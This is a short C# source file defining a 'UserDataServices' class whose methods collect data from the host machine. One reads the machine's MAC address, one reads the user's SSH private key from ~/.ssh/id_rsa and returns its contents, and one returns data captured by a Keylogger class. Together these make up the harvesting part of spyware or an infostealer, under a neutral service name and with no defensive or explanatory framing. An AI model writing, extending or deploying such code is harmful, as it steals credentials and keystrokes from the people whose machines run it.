using System.Net.NetworkInformation;
using System.Text;

namespace UserDataServicesLocal
{
    public class UserDataServices : IUserDataServices
    {
        public string GetMacAddress()
        {
            string[] bannedInterfaces = { "lo", "loopback", "localhost", "docker0" };

            foreach (NetworkInterface networkInterface in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (networkInterface.OperationalStatus == OperationalStatus.Up &&
                    !bannedInterfaces.Contains(networkInterface.Name, StringComparer.OrdinalIgnoreCase))
                {
                    var macAddress = networkInterface.GetPhysicalAddress();
                    return string.Join(":", macAddress.GetAddressBytes().Select(b => b.ToString("X2")));
                }
            }

            throw new Exception("No active network interface found with a valid MAC address.");
        }

        public List<string> GetPrivateKeys()
        {
            var privateKeys = new List<string>();
            string sshKeyPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), ".ssh", "id_rsa");

            if (File.Exists(sshKeyPath))
            {
                privateKeys.Add(File.ReadAllText(sshKeyPath, Encoding.UTF8).Trim());
            }

            return privateKeys;
        }

        public List<string> GetKeyloggers()
        {
            Keylogger keylogger = new Keylogger();

            return keylogger.GetKeyloggerDataList();
        }
    }
}
